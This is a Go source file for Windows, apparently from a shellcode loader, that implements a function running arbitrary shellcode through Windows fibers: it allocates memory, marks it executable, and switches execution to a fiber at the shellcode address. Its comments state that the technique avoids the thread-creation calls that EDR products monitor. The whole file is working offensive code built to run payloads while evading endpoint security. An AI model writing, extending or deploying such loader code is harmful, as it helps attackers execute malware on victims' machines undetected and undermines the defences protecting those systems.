//go:build windows

package runner

import (
	"fmt"
	"syscall"
)

var (
	modKernelFiber   = syscall.NewLazyDLL("kernel32.dll")
	procConvToFiber  = modKernelFiber.NewProc("ConvertThreadToFiber")
	procCreateFiber  = modKernelFiber.NewProc("CreateFiber")
	procSwitchToFiber = modKernelFiber.NewProc("SwitchToFiber")
)

// runFiber executes shellcode using Windows Fibers instead of a new thread.
//
// Execution path:
//   NtAllocateVirtualMemory(RW) → copy → NtProtectVirtualMemory(RX)
//   → ConvertThreadToFiber(current thread) → CreateFiber(shellcode addr)
//   → SwitchToFiber(shellcode fiber)
//
// Fiber execution runs on the CURRENT thread's stack and scheduler, not a new
// thread. This avoids the CreateThread → NtCreateThreadEx call chain that many
// EDR products monitor. The current thread does NOT return from SwitchToFiber
// until the shellcode fiber terminates or explicitly switches back.
func runFiber(sc []byte) error {
	size := uintptr(len(sc))

	addr, err := allocRW(sc)
	if err != nil {
		return err
	}
	if err := makeRX(addr, size); err != nil {
		return err
	}

	// Convert the current thread to a fiber so we can call CreateFiber.
	// lpParameter=0 — no fiber-local storage initializer needed.
	mainFiber, _, _ := procConvToFiber.Call(0)
	if mainFiber == 0 {
		return fmt.Errorf("ConvertThreadToFiber failed")
	}

	// Create a fiber that starts at the shellcode entry point.
	// Stack size 0 = use default (1 MB).
	scFiber, _, _ := procCreateFiber.Call(0, addr, 0)
	if scFiber == 0 {
		return fmt.Errorf("CreateFiber failed")
	}

	// Switch to the shellcode fiber — execution transfers here.
	// Returns only if shellcode switches back to mainFiber.
	procSwitchToFiber.Call(scFiber)
	return nil
}
